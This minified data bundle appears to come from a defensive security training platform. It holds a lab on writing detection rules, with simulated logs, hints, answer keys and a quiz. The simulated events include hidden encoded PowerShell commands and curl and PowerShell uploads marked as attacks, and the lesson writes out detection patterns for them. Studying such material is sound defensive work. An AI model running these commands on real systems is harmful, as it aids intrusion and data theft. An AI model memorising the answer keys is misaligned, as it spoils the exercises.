SQBFAFgAIAAoAE4A...",evil:"doc"},{time:"08:30:44",computer:"WS-04",user:"grace",parent:"explorer.exe",program:"tablewright.exe",command:"tablewright.exe"},{time:"08:41:19",computer:"WS-12",user:"martin",parent:"explorer.exe",program:"powershell.exe",command:"powershell.exe"},{time:"08:55:31",computer:"WS-04",user:"grace",parent:"docwriter.exe",program:"printui.exe",command:'printui.exe /p "2nd floor"'},{time:"09:05:02",computer:"WS-02",user:"lily",parent:"explorer.exe",program:"shipsync.exe",command:"shipsync.exe"},{time:"09:05:04",computer:"WS-02",user:"lily",parent:"shipsync.exe",program:"powershell.exe",command:"powershell.exe -NoProfile -Command Get-Date"},{time:"10:20:37",computer:"WS-04",user:"grace",parent:"mailbox.exe",program:"tablewright.exe",command:"tablewright.exe C:\\Users\\grace\\Downloads\\prices.xlsm"},{time:"10:20:49",computer:"WS-04",user:"grace",parent:"tablewright.exe",program:"powershell.exe",command:"powershell.exe -W Hidden -EncodedCommand JABjAD0A...",evil:"table"},{time:"11:15:12",computer:"WS-07",user:"owen",parent:"tideagent.exe",program:"powershell.exe",command:"powershell.exe -NoProfile -EncodedCommand RwBlAHQALQBEAGkAcwBrAA=="},{time:"13:02:55",computer:"WS-09",user:"tyler",parent:"explorer.exe",program:"docwriter.exe",command:"docwriter.exe C:\\plans\\yard.docx"},{time:"14:44:08",computer:"SRV-1",user:"martin",parent:"services.exe",program:"powershell.exe",command:"powershell.exe -File C:\\Scripts\\clean-temp.ps1"},{time:"15:10:21",computer:"WS-02",user:"lily",parent:"explorer.exe",program:"notepad.exe",command:"notepad.exe C:\\notes\\encoder.txt"}]},{id:"spray",title:"Password spraying",tab:"2 Sign-ins",tag:"T1110.003",file:"~/rules/password-spraying.yml",logsource:["category: authentication"],when:"one morning",lead:`One address tried one password on many accounts. No single line is suspicious: everybody mistypes a password now and then. The alarm must count.

10.20.4.9 is the computer in the canteen, where many people sign in. 10.20.4.21 is Martin, after his holidays.`,fields:["result","user","address"],show:["time","user","address","result"],max:0,refuse:[{in:"where",field:["user","address"],text:"It names an address or a user of this one attack. Tomorrow he has another address. Count instead."},{in:"not",field:["user","address"],text:"This person or computer is invisible for the alarm from now on. Without an exception it works too, when you count the right thing."},{in:"group",field:["user"],text:"It counts lines. Somebody who mistypes his own password again and again after the holidays makes as many of them. Count different users."}],events:[{time:"06:58:12",user:"mary",address:"10.20.4.9",result:"ok"},{time:"07:03:40",user:"lily",address:"10.20.4.9",result:"ok"},{time:"07:21:09",user:"owen",address:"10.20.4.9",result:"ok"},{time:"07:33:18",user:"grace",address:"10.20.4.9",result:"ok"},{time:"07:41:02",user:"martin",address:"10.20.4.21",result:"fail"},{time:"07:41:09",user:"martin",address:"10.20.4.21",result:"fail"},{time:"07:41:15",user:"martin",address:"10.20.4.21",result:"fail"},{time:"07:41:30",user:"martin",address:"10.20.4.21",result:"fail"},{time:"07:41:44",user:"martin",address:"10.20.4.21",result:"fail"},{time:"07:42:01",user:"martin",address:"10.20.4.21",result:"fail"},{time:"07:42:20",user:"martin",address:"10.20.4.21",result:"fail"},{time:"07:42:41",user:"martin",address:"10.20.4.21",result:"fail"},{time:"07:43:05",user:"martin",address:"10.20.4.21",result:"fail"},{time:"07:43:30",user:"martin",address:"10.20.4.21",result:"fail"},{time:"07:44:02",user:"martin",address:"10.20.4.21",result:"fail"},{time:"07:51:10",user:"martin",address:"10.20.4.21",result:"ok"},{time:"08:00:12",user:"tyler",address:"10.20.4.9",result:"fail"},{time:"08:02:40",user:"jason",address:"10.20.4.9",result:"fail"},{time:"08:03:05",user:"paige",address:"10.20.4.9",result:"fail"},{time:"08:03:20",user:"paige",address:"10.20.4.9",result:"ok"},{time:"08:31:04",user:"mary",address:"198.51.100.140",result:"fail",evil:"spray"},{time:"08:31:24",user:"martin",address:"198.51.100.140",result:"fail",evil:"spray"},{time:"08:31:57",user:"paige",address:"198.51.100.140",result:"fail",evil:"spray"},{time:"08:32:23",user:"lily",address:"198.51.100.140",result:"fail",evil:"spray"},{time:"08:32:42",user:"tyler",address:"198.51.100.140",result:"fail",evil:"spray"},{time:"08:33:00",user:"owen",address:"198.51.100.140",result:"fail",evil:"spray"},{time:"08:33:22",user:"jason",address:"198.51.100.140",result:"fail",evil:"spray"},{time:"08:33:55",user:"grace",address:"198.51.100.140",result:"fail",evil:"spray"},{time:"08:34:24",user:"dylan",address:"198.51.100.140",result:"fail",evil:"spray"},{time:"08:34:52",user:"ruth",address:"198.51.100.140",result:"fail",evil:"spray"},{time:"08:35:10",user:"colin",address:"198.51.100.140",result:"fail",evil:"spray"},{time:"08:35:36",user:"nora",address:"198.51.100.140",result:"fail",evil:"spray"},{time:"09:10:51",user:"jason",address:"10.20.4.9",result:"fail"},{time:"09:11:07",user:"jason",address:"10.20.4.9",result:"ok"},{time:"11:25:03",user:"tyler",address:"10.20.4.9",result:"fail"}]},{id:"out",title:"Data goes to a storage service",tab:"3 Uploads",tag:"T1567.002",file:"~/rules/cloud-upload.yml",logsource:["category: proxy"],when:"one day",lead:`Somebody sent files from the laptop of Grace to a storage service, twice, with two different programs. But the service is also used for good reasons: our backup goes there every night, and Ruth from marketing sends photos with the browser.

Write the rule on your own.`,fields:["host","method","agent","user","computer"],show:["time","computer","user","agent","host","method","megabytes"],max:0,refuse:[{in:"where",field:["user","computer"],text:"It names the user or the computer of this one attack. Tomorrow he uses another laptop. Describe what he does."},{in:"not",field:["user","computer"],allow:["backup","SRV-1"],text:"A whole person gets an exception. Whoever takes over the account of Ruth can then upload everything. What does she use for her uploads, and the attacker does not?"}],events:[{time:"02:00:11",computer:"SRV-1",user:"backup",agent:"restic/0.17",host:"box.cloudstore.example",method:"PUT",megabytes:"2210"},{time:"07:44:19",computer:"WS-02",user:"lily",agent:"Tidebrowser/131",host:"www.harbour-authority.example",method:"GET",megabytes:"0"},{time:"08:15:33",computer:"WS-05",user:"ruth",agent:"Tidebrowser/131",host:"box.cloudstore.example",method:"PUT",megabytes:"34"},{time:"08:40:02",computer:"WS-05",user:"ruth",agent:"Tidebrowser/131",host:"box.cloudstore.example",method:"PUT",megabytes:"28"},{time:"09:12:46",computer:"WS-12",user:"martin",agent:"curl/8.7",host:"packages.example",method:"GET",megabytes:"0"},{time:"09:58:20",computer:"WS-09",user:"tyler",agent:"Tidebrowser/131",host:"weather.example",method:"GET",megabytes:"0"},{time:"10:31:07",computer:"WS-04",user:"grace",agent:"curl/8.7",host:"box.cloudstore.example",method:"PUT",megabytes:"48",evil:"curl"},{time:"11:02:15",computer:"WS-07",user:"owen",agent:"Tidebrowser/131",host:"box.cloudstore.example",method:"GET",megabytes:"0"},{time:"12:20:40",computer:"WS-05",user:"ruth",agent:"Tidebrowser/131",host:"box.cloudstore.example",method:"PUT",megabytes:"61"},{time:"13:37:52",computer:"WS-04",user:"grace",agent:"PowerShell/5.1",host:"box.cloudstore.example",method:"PUT",megabytes:"112",evil:"ps"},{time:"15:08:09",computer:"SRV-1",user:"backup",agent:"restic/0.17",host:"box.cloudstore.example",method:"GET",megabytes:"1"},{time:"16:45:30",computer:"WS-12",user:"martin",agent:"curl/8.7",host:"tickets.harbourline.lab",method:"POST",megabytes:"1"}]}]}},risk:{dossier:{title:"The morning of Martin",judge:"What do you say?",empty:"Choose a question.",items:[{id:"tired",name:"214 alarms",sub:"The alarm works",tabs:[{t:"Martin",body:'"The rule says: call me for every PowerShell. It finds the attack for sure. After the tenth alarm I only click them away."'}],ask:[{id:"d",label:"What is the problem?",options:["There is none, it finds the attack","A rule that nobody reads any more finds nothing","PowerShell should be deleted from every computer"],want:["A rule that nobody reads any more finds nothing"],yes:"This is called alert fatigue. Real attacks have been missed because of it, although the alarm was there.",no:"Who reads alarm number 97?"}]},{id:"silent",name:"The silent alarm",sub:"No alarm for three weeks",tabs:[{t:"Paige",body:'"The rule for new accounts has not said anything for three weeks. So nobody has made an account. Or is it broken? How would we know?"'}],ask:[{id:"d",label:"What do you do?",options:["Wait for an attack","Make a test account yourself, and see whether the alarm comes","Lower the threshold, until something comes"],want:["Make a test account yourself, and see whether the alarm comes"],yes:"Test alarms like smoke detectors: press the button. Agree on it beforehand, so that nobody gets a fright, and write down the day.",no:"How do you find out whether a smoke detector works?"}]},{id:"except",name:"The exception",sub:'"But none of these: user is martin"',tabs:[{t:"Owen",body:'"Most false alarms came from Martin. So I wrote an exception: nothing that Martin does is reported any more. Now it is quiet."'}],ask:[{id:"d",label:"What is wrong with it?",options:["Nothing, he is the administrator","Whoever has the account of Martin becomes invisible","The exception should also contain Mary"],want:["Whoever has the account of Martin becomes invisible"],yes:"Make exceptions as narrow as possible: this program, started by that one, on these computers. Never a whole person, least of all the administrator.",no:"Which account does an attacker like most?"}]}]}}},checks:[{id:"seven",title:"Look at all seven tactics in the **Defence Library**",type:"simulated_state",condition:"d3.seen.Model && d3.seen.Harden && d3.seen.Detect && d3.seen.Isolate && d3.seen.Deceive && d3.seen.Evict && d3.seen.Restore",see:{t:"Seven words for the defence",id:"s-seven-words-for-the-defence"},near:[{k:"if",cond:"d3.seen.Model && d3.seen.Harden && d3.seen.Detect && d3.seen.Isolate",html:"Now the three on the right: Deceive, Evict and Restore."},{k:"if",cond:"d3.tactic",html:"Go on until you have seen all seven."}],hints:["The Defence Library is open. At the top are seven buttons.","Click on each of them once, also on the ones that sound clear.","Model, Harden, Detect, Isolate, Deceive, Evict, Restore."],learnHtml:"You have spent some labs in the head of an attacker. Now change sides. D3FEND sorts everything that defenders do into seven tactics. Click through all of them once and read the line below the buttons. You will need the words in a moment.",answer:{steps:["Model, Harden, Detect, Isolate, Deceive, Evict, Restore."]},titleHtml:"Look at all seven tactics in the <strong>Defence Library</strong>"},{id:"board",title:"What does Harbourline do already? Sort the ten measures on the **Sorting Board**",type:"simulated_state",condition:"lane.d3 == ok",see:{t:"Seven words for the defence",id:"s-seven-words-for-the-defence"},near:[{k:"if",cond:"lane.d3.n >= 8",html:"Nearly. Look at the red cards."},{k:"if",cond:"lane.d3.fake == Detect",html:"It has an alarm, that is true. But why does the file exist at all? Nobody needs it."}],hints:["Before: Model and Harden. A wall: Isolate. A bell: Detect. A trap: Deceive. After it was noticed: Evict, then Restore.","A list protects nothing, but without it you do not know what to protect: Model.","List: Model. Second proof, updates: Harden. Failed sign-ins: Detect. Network of the cranes, allowed programs: Isolate. False file: Deceive. Lock, end the program: Evict. Backup: Restore."],learnHtml:"Harbourline does a lot already, but nobody has ever sorted it. The board shows at one look where the company is strong and where nothing happens. Ask for each card: does it work before, during or after an attack?",answer:{steps:["List: Model.","Second proof, updates: Harden.","Failed sign-ins: Detect.","Network of the cranes, allowed programs: Isolate.","False file: Deceive.","Lock, end the program: Evict.","Backup: Restore."]},titleHtml:"What does Harbourline do already? Sort the ten measures on the <strong>Sorting Board</strong>"},{id:"against",title:"Password spraying is T1110.003. Which defences work on the same thing? Open the second tab of the library, and enter the number",type:"simulated_state",condition:"d3.for == T1110.003",see:{t:"Where attack and defence meet",id:"s-where-attack-and-defence-meet"},near:[{k:"if",cond:"d3.for",html:"This is another attack. We look for T1110.003."}],hints:["In the Defence Library, choose the tab <code>Against a technique</code>.","Enter <code>T1110.003</code>, or click on the button with this number."],learnHtml:"Now the useful part. You have an attack, and you look for ideas. D3FEND shows which defences work on the same thing. For password spraying the thing is the password.",answer:{steps:["Enter <code>T1110.003</code>, or click on the button with this number."]},titleHtml:"Password spraying is T1110.003. Which defences work on the same thing? Open the second tab of the library, and enter the number"},{id:"trap",title:"One of these defences is a trap. What is its number?",type:"answer_submitted",prompt:"D3-...",accept:["D3-DUC","DUC","decoy user credential","d3-duc decoy user credential"],see:{t:"Where attack and defence meet",id:"s-where-attack-and-defence-meet"},near:[{k:"ans",v:"D3-MFA",html:"This is Multi-factor Authentication, under Harden. It is no trap."},{k:"ans",v:"Deceive",html:"This is the tactic. Which defence stands below it?"}],hints:["Traps belong to one of the seven tactics. Which one?","Scroll down to <code>Deceive</code>.","Decoy User Credential has the number <strong>D3-DUC</strong>."],learnHtml:"The list is long, and sorted by tactics. One idea in it is a little mean: you let the attacker find something that belongs to nobody. Whoever uses it has given himself away, because no honest person knows about it.",answer:{v:"D3-DUC"},titleHtml:"One of these defences is a trap. What is its number?"},{id:"tired",title:"Before you build something better: what is wrong with the alarm of Martin? First question in **The morning of Martin**",type:"simulated_state",condition:"case.tired == ok",see:{t:"An alarm needs care",id:"s-an-alarm-needs-care"},near:[{k:"if",cond:"case.tired == open",html:"Imagine you are Martin, and it is alarm number 97. Do you still read it?"}],hints:["Open <code>The morning of Martin</code>, first entry.","What does Martin do with the alarms after the tenth one?","A rule that nobody reads any more finds nothing."],learnHtml:"214 alarms, and the attack was number 97. Technically the rule is right: it has found the attack. Before you repair it, say clearly what is wrong with it. It is one of the most frequent mistakes in this work.",answer:{steps:["A rule that nobody reads any more finds nothing."]},titleHtml:"Before you build something better: what is wrong with the alarm of Martin? First question in <strong>The morning of Martin</strong>"},{id:"naive",title:"**Rule Bench**, first tab. Let the rule *command contains -enc* run. How many false alarms does it give?",type:"answer_submitted",prompt:"Number",accept:["4","four"],see:{t:"From an idea to a rule",id:"s-from-an-idea-to-a-rule"},near:[{k:"ans",v:"6",html:"These are all lines that fit. Two of them are the attacks."},{k:"ans",v:"2",html:"These are the attacks. How many yellow lines are there?"}],hints:["In the Rule Bench, below <code>All of these must fit</code>, press <code>Add a line</code>.","Choose the field <code>command</code>, then <code>contains</code>, and write <code>-enc</code>. Then <code>Run the rule</code>.","Both attacks are found, and there are <strong>4</strong> false alarms."],learnHtml:"First step: begin wide. What do all variants of this attack have in common? The command is encoded, so that nobody can read it. Write one single line, run the rule, and look at what comes with it.",answer:{v:"4"},titleHtml:"<strong>Rule Bench</strong>, first tab. Let the rule <em>command contains -enc</em> run. How many false alarms does it give?"},{id:"ps",title:"Now make it good: both attacks, no false alarm",type:"simulated_state",condition:"rule.ps == ok",see:{t:"From an idea to a rule",id:"s-from-an-idea-to-a-rule"},near:[{k:"if",cond:"rule.ps == narrow",html:"The numbers fit, but the rule is refused. The red text in the window says why. Take the program that starts the harmless ones: <code>parent</code>."},{k:"if",cond:"rule.ps.missed > 0",html:"One attack is not found any more. A line is too narrow. The two attacks have different parents."},{k:"if",cond:"rule.ps.false > 0",html:"There are still false alarms. What do the yellow lines have in common?"}],hints:["Which program started PowerShell in the yellow lines? Look at the column parent.","Below <code>But none of these</code>, add a line.","<code>parent</code> <code>is</code> <code>tideagent.exe</code>. Then run the rule again."],learnHtml:"Second step: look at the yellow lines. They have something in common, and it is not the user. Third step: write an exception that is as narrow as possible. It must not make the attacker invisible.",answer:{steps:["<code>parent</code> <code>is</code> <code>tideagent.exe</code>.","Then run the rule again."]},titleHtml:"Now make it good: both attacks, no false alarm"},{id:"single",title:"Second tab. Write the rule *result is fail*, without counting. How many lines does it find?",type:"answer_submitted",prompt:"Number",accept:["28"],see:{t:"Counting over time",id:"s-counting-over-time"},near:[{k:"ans",v:"12",html:"These are only the tries of the attacker. How many lines does the rule find in total?"},{k:"ans",v:"16",html:"These are the false ones. How many lines fit altogether?"}],hints:["Tab <code>2 Sign-ins</code>. Add a line: field <code>result</code>, comparison <code>is</code>, value <code>fail</code>.","Run the rule and read <code>Lines that fit</code>.","It finds <strong>28</strong> lines: the attacker, Martin after his holidays, and the canteen."],learnHtml:"Second tab, another kind of attack. Begin as before with one simple line. You will see that a rule about single lines cannot work here: a mistyped password of Paige and a try of the attacker look exactly the same.",answer:{v:"28"},titleHtml:"Second tab. Write the rule <em>result is fail</em>, without counting. How many lines does it find?"},{id:"spray",title:"Use **Count over time**, so that only the attacker is found, and neither the canteen nor Martin",type:"simulated_state",condition:"rule.spray == ok && rule.spray.kinds ~ /group/",see:{t:"Counting over time",id:"s-counting-over-time"},near:[{k:"if",cond:"rule.spray == narrow",html:"The numbers fit, but the rule is refused. The red text in the window says why. Count different <code>user</code> for the same <code>address</code>."},{k:"if",cond:"rule.spray == ok",html:"It fits, but a rule about single lines cannot work here. Use <code>Count over time</code>."},{k:"if",cond:"rule.spray.kinds ~ /group/ && rule.spray.false > 0",html:"There is still a false alarm. Are you counting events? Count different users."},{k:"if",cond:"rule.spray.kinds ~ /group/ && rule.spray.missed > 0",html:"The attacker is not found any more. Is the number too high, the time too short, or did you count the wrong thing?"}],hints:["Switch on <code>Count over time</code>. Leave the line <code>result is fail</code>.","Many different users, for the same address, within some minutes.","At least <code>6</code>, different <code>user</code>, for the same <code>address</code>, within <code>10</code> minutes. Then run the rule."],learnHtml:"Now count. The question is only: what? Martin has eleven failures, that is more than many attackers have. But all of them are for one account. The attacker is different: he has many accounts.",answer:{steps:["At least <code>6</code>, different <code>user</code>, for the same <code>address</code>, within <code>10</code> minutes.","Then run the rule."]},titleHtml:"Use <strong>Count over time</strong>, so that only the attacker is found, and neither the canteen nor Martin"},{id:"out",title:"Third tab: write the rule for the uploads without help",type:"simulated_state",condition:"rule.out == ok",see:{t:"From an idea to a rule",id:"s-from-an-idea-to-a-rule"},near:[{k:"if",cond:"rule.out == narrow",html:"The numbers fit, but the rule is refused. The red text in the window says why. Describe the program, not the person."},{k:"if",cond:"rule.out.missed > 0",html:"One of the two attacks is missing. He used two different programs, curl and PowerShell. Look at the red line."},{k:"if",cond:"rule.out.false > 0",html:"Look at the yellow lines. Backup, or browser?"}],hints:["Wide: the host is <code>box.cloudstore.example</code>, and the method is <code>PUT</code>.","The yellow lines are the nightly backup and Ruth with her browser.","Exceptions: <code>user is backup</code>, and <code>agent starts with Tidebrowser</code>. The attacker uses curl and PowerShell."],learnHtml:"Third tab, and this time you do all three steps alone. Begin wide: what is an upload to this service? Then look at the yellow lines: who does that for good reasons? You will need two exceptions.",answer:{steps:["Exceptions: <code>user is backup</code>, and <code>agent starts with Tidebrowser</code>.","The attacker uses curl and PowerShell."]},titleHtml:"Third tab: write the rule for the uploads without help"},{id:"text",title:"Every rule was also saved as text, in `~/rules`. In `hidden-powershell.yml`: which ATT&CK tag does it have?",detail:"The format is called Sigma",type:"answer_submitted",prompt:"attack....",accept:["attack.t1059.001","t1059.001"],see:{t:"Sigma",id:"s-sigma"},near:[{k:"ans",v:"experimental",html:"This is the status. Look below <code>tags</code>."},{k:"prog",name:"cat"}],hints:["The files are in <code>~/rules</code>. A file appears when you have run the rule.","<code>cat ~/rules/hidden-powershell.yml</code>","Below <code>tags</code> stands <strong>attack.t1059.001</strong>."],learnHtml:"Rules are worth more when others can use them. That is why there is a common format, Sigma. Rule Bench saves each rule as such a text. Look at one, and find the line that connects it with the ATT&amp;CK map.",answer:{v:"attack.t1059.001"},titleHtml:"Every rule was also saved as text, in <code>~/rules</code>. In <code>hidden-powershell.yml</code>: which ATT&amp;CK tag does it have?",detailHtml:"The format is called Sigma"},{id:"care",title:"An alarm needs care. Answer the two other questions in **The morning of Martin**",type:"simulated_state",condition:"case.silent == ok && case.except == ok",see:{t:"An alarm needs care",id:"s-an-alarm-needs-care"},near:[{k:"if",cond:"case.silent == ok",html:"Now the exception of Owen. Who becomes invisible with it?"},{k:"if",cond:"case.except == ok",html:"Now the silent alarm. How do you find out whether it still works?"}],hints:["They are the second and the third entry in <code>The morning of Martin</code>.","How do you test a smoke detector? And which account does an attacker like most?","Make a test account yourself. And: whoever has the account of Martin becomes invisible."],learnHtml:"Two questions that come weeks later. One rule says nothing any more, and another one has got an exception that is too comfortable. Both have the same danger: everybody believes that somebody is watching.",answer:{steps:["Make a test account yourself.","And: whoever has the account of Martin becomes invisible."]},titleHtml:"An alarm needs care. Answer the two other questions in <strong>The morning of Martin</strong>"}],flags:[],quiz:[{id:"q1",prompt:"What is the difference between D3FEND and ATT&CK?",options:["ATT&CK describes attacks, D3FEND describes defences","ATT&CK is for Windows, D3FEND for Linux and for the cloud","D3FEND is the paid version of ATT&CK, with more detail","D3FEND is only for the military"],correct:0,explanation:"Both are kept by MITRE. The link between them are the things that both touch, for example a password or a file.",promptHtml:"What is the difference between D3FEND and ATT&amp;CK?",optionsHtml:["ATT&amp;CK describes attacks, D3FEND describes defences","ATT&amp;CK is for Windows, D3FEND for Linux and for the cloud","D3FEND is the paid version of ATT&amp;CK, with more detail","D3FEND is only for the military"],explHtml:"Both are kept by MITRE. The link between them are the things that both touch, for example a password or a file."},{id:"q2",prompt:"A rule finds every attack and gives 200 false alarms a day. How good is it?",options:["Good enough, if somebody works on weekends","Very good, because no attack is missed","Bad, soon nobody will look at it","That depends only on how fast the computer is"],correct:2,explanation:"Alarms are read by people. Too many of them, and the real one drowns.",promptHtml:"A rule finds every attack and gives 200 false alarms a day. How good is it?",optionsHtml:["Good enough, if somebody works on weekends","Very good, because no attack is missed","Bad, soon nobody will look at it","That depends only on how fast the computer is"],explHtml:"Alarms are read by people. Too many of them, and the real one drowns."},{id:"q3",prompt:"Why do you count different *users* for each address when you look for password spraying?",options:["Because addresses are easier to sort","Because users have shorter names than addresses","Because failed sign-ins without a user are not written into the log","Because the attacker tries each account only once or twice"],correct:3,explanation:"Somebody who forgot his password gives many failures for one user. Somebody who sprays gives one failure for each of many users.",promptHtml:"Why do you count different <em>users</em> for each address when you look for password spraying?",optionsHtml:["Because addresses are easier to sort","Because users have shorter names than addresses","Because failed sign-ins without a user are not written into the log","Because the attacker tries each account only once or twice"],explHtml:"Somebody who forgot his password gives many failures for one user. Somebody who sprays gives one failure for each of many users."},{id:"q4",prompt:"Which exception is the best one for a rule about PowerShell?",options:["Everything that the administrator does","Everything on servers","The update program, when it is the parent","Everything before nine o'clock, because then the updates run"],correct:2,explanation:"The narrower, the better. But check that an attacker cannot use the same name: a good rule also looks at the full path of the program.",promptHtml:"Which exception is the best one for a rule about PowerShell?",optionsHtml:["Everything that the administrator does","Everything on servers","The update program, when it is the parent","Everything before nine o&#39;clock, because then the updates run"],explHtml:"The narrower, the better. But check that an attacker cannot use the same name: a good rule also looks at the full path of the program."},{id:"q5",prompt:"You find the attacker, lock the account and delete his program. Which tactic of D3FEND is that?",options:["Restore","Deceive","Evict","Harden"],correct:2,explanation:"To evict means to throw somebody out. Restore comes afterwards: bringing back what he has broken.",promptHtml:"You find the attacker, lock the account and delete his program. Which tactic of D3FEND is that?",optionsHtml:["Restore","Deceive","Evict","Harden"],explHtml:"To evict means to throw somebody out. Restore comes afterwards: bringing back what he has broken."}],groups:[{title:"The other side",checks:["seven","board","against","trap"]},{title:"The alarm of Martin",checks:["tired","naive","ps"]},{title:"Count, not look",checks:["single","spray"]},{title:"On your own",checks:["out","text","care"]}],walk:`<ol>
<li>Defence Library: click on all seven tactics once.</li>
<li>Sorting Board: list in Model, second proof and updates in Harden, alarm in Detect, own network and allowed programs in Isolate, false file in Deceive, lock and end in Evict, backup in Restore.</li>
<li>Second tab, T1110.003.</li>
<li>Under Deceive: Decoy User Credential, D3-DUC.</li>
<li>A rule that nobody reads any more finds nothing.</li>
<li><code>command contains -enc</code>: both attacks, and 4 false alarms from Tide Agent.</li>
<li>Exception: <code>parent is tideagent.exe</code>.</li>
<li><code>result is fail</code>: 28 lines.</li>
<li>At least 6 different user, for the same address, within 10 minutes.</li>
<li><code>host is box.cloudstore.example</code>, <code>method is PUT</code>, but not <code>user is backup</code> and not <code>agent starts with Tidebrowser</code>.</li>
<li><code>cat ~/rules/hidden-powershell.yml</code>: attack.t1059.001.</li>
<li>Test it yourself, and no exception for a whole person.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>The seven tactics of the defenders</li>
<li>How an attack and a defence meet at the same thing</li>
<li>To write a rule, test it, and make it better</li>
<li>To count over time, when single lines say nothing</li>
<li>Why an alarm that rings too often is as bad as none</li>
</ul>
<h2 id="s-seven-words-for-the-defence">Seven words for the defence</h2>
<p><strong>D3FEND</strong> is the counterpart of ATT&amp;CK: a collection of <em>defences</em>, with names, numbers and definitions. It also comes from MITRE. The library here has version 1.6 from August 2026.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Tactic</th>
<th>In plain words</th>
<th>Example</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Model</strong></td>
<td>Know what you have</td>
<td>A list of all computers and accounts</td>
</tr>
<tr>
<td><strong>Harden</strong></td>
<td>Make it harder beforehand</td>
<td>Updates, second proof, encryption</td>
</tr>
<tr>
<td><strong>Detect</strong></td>
<td>Notice it</td>
<td>Look at sign-ins, programs, traffic</td>
</tr>
<tr>
<td><strong>Isolate</strong></td>
<td>Keep things apart</td>
<td>Networks, firewalls, only allowed programs</td>
</tr>
<tr>
<td><strong>Deceive</strong></td>
<td>Lay a trap</td>
<td>A false file or a false account with an alarm</td>
</tr>
<tr>
<td><strong>Evict</strong></td>
<td>Throw him out</td>
<td>Lock the account, end the program</td>
</tr>
<tr>
<td><strong>Restore</strong></td>
<td>Bring it back</td>
<td>Files from the backup, new passwords</td>
</tr>
</tbody></table></div>
<p>A defence has a number that begins with <code>D3-</code>, such as D3-MFA for <em>Multi-factor Authentication</em>.</p>
<h2 id="s-where-attack-and-defence-meet">Where attack and defence meet</h2>
<p>Between both lists stands a third idea: the <strong>digital artefact</strong>. That is a thing on which both sides work: a password, a file, a process, network traffic.</p>
<p>Password spraying <em>tries out</em> passwords. Multi-factor Authentication <em>makes the password alone worthless</em>. Both touch the artefact &quot;password&quot;. So D3FEND can answer the question: &quot;Here is an attack. What works on the same thing?&quot;</p>
<p>In the Defence Library, open the second tab and enter an ATT&amp;CK number. The list is a source of ideas, not an order. Not every defence in it is sensible for you, and some connections are very general. You still have to think: does this stop exactly this attack, and can we do it?</p>
<h2 id="s-from-an-idea-to-a-rule">From an idea to a rule</h2>
<p>A <strong>detection</strong> is a rule that a program applies to all events: if this and this fits, call somebody. Every rule can be wrong in two ways:</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>The rule calls</th>
<th>The rule is silent</th>
</tr>
</thead>
<tbody><tr>
<td>It is an attack</td>
<td>Found</td>
<td><strong>Missed</strong></td>
</tr>
<tr>
<td>It is normal work</td>
<td><strong>False alarm</strong></td>
<td>Right</td>
</tr>
</tbody></table></div>
<p>Good rules are written in three steps:</p>
<ol>
<li><strong>Begin wide.</strong> What do all variants of the attack have in common? <code>powershell -enc</code>, <code>powershell -EncodedCommand</code> and <code>powershell -W Hidden -ENC</code> all contain <code>-enc</code>. (Big and small letters make no difference here.)</li>
<li><strong>Look at the false alarms.</strong> What do <em>they</em> have in common? Perhaps one program that is allowed to do this.</li>
<li><strong>Make a narrow exception.</strong> Not &quot;everything that Martin does&quot;, but &quot;started by Tide Agent&quot;.</li>
</ol>
<p>Never write a rule that fits only the one attack that you have in front of you. Tomorrow the file has another name. The same is true for the name of a user, a computer or an address. Rule Bench refuses such rules, even if the numbers are right, and tells you why.</p>
<pre><code>All of these must fit      program is powershell.exe
                           command contains -enc
But none of these          parent is ...
</code></pre>
<h2 id="s-counting-over-time">Counting over time</h2>
<p>Some attacks do not show in a single line. Everybody mistypes a password. But one address with failures for twelve <em>different</em> users in five minutes, that is spraying.</p>
<pre><code>result is fail
at least 6 different user, for the same address, within 10 minutes
</code></pre>
<p>Choose the numbers by looking at normal days. In the canteen, three people may mistype within some minutes. Six different ones hardly ever.</p>
<p>And think about <em>what</em> you count. Eleven failures from one address can be one person after the holidays. Count users, not lines.</p>
<h2 id="s-sigma">Sigma</h2>
<p>Different products have different languages for rules. <strong>Sigma</strong> is an open format in which people exchange them. A program translates it for each product. Rule Bench saves your rules in this style, in <code>~/rules</code>:</p>
<pre><code>title: Hidden PowerShell
logsource:
    category: process_creation
    product: windows
detection:
    selection:
        command|contains: &#39;-enc&#39;
    filter:
        parent: &#39;...&#39;
    condition: selection and not filter
tags:
    - attack.t1059.001
</code></pre>
<p>(In real Sigma rules the fields have the names of the log source: <code>Image</code>, <code>ParentImage</code>, <code>CommandLine</code>. The tag connects the rule with the ATT&amp;CK map. Counting over time needs an additional correlation rule. Here it is only a comment.)</p>
<h2 id="s-an-alarm-needs-care">An alarm needs care</h2>
<ul>
<li><strong>Too many alarms.</strong> After the tenth one, people click them away. This is called <strong>alert fatigue</strong>, and it has cost many companies the one alarm that mattered.</li>
<li><strong>No alarm at all.</strong> Is everything quiet, or is the rule broken? Test it like a smoke detector: do the harmless version of the attack yourself, agreed beforehand, and see whether it rings.</li>
<li><strong>Exceptions grow.</strong> Look at them every few months. An exception for a person or a whole folder is a door for attackers.</li>
</ul>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://d3fend.mitre.org/" target="_blank" rel="noopener noreferrer">MITRE D3FEND</a></li>
<li><a href="https://sigmahq.io/" target="_blank" rel="noopener noreferrer">Sigma: the open format for detection rules</a></li>
<li><a href="https://attack.mitre.org/detectionstrategies/" target="_blank" rel="noopener noreferrer">ATT&amp;CK: Detection strategies</a></li>
</ul>
`,module:"24-frameworks"},{schema_version:1,id:"07-pain-and-diamond",title:"Pain and diamonds",summary:"You block the address of an attacker, and tomorrow he has another one. Find out which of your alarms really hurt him. Then use the second classic of this work, the diamond, and discover that three companies were attacked by the same hand.",track:"core",difficulty:"intermediate",estimated_minutes:50,tags:["pyramid of pain","diamond model","indicators","ioc","ttp","pivoting","threat intelligence"],objectives:["Sort indicators by how much their loss hurts the attacker","Explain why a list of hashes gets old quickly","Describe an event with the four corners of the diamond model","Find connected attacks by pivoting","Say what a shared trace proves and what it does not"],standards:{mitre_attack:["T1105","T1071.001","T1560.001","T1583.001"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["risk","frames"],apps:["pain","lanes","diamond","terminal","dossier","guide"],open:["pain"],banner:!1,notify:{title:"He is back again",body:"Martin: I have blocked the fingerprint of kit.exe on Tuesday. On Wednesday the same thing came again, with another fingerprint. I have blocked this one as well. Guess what came 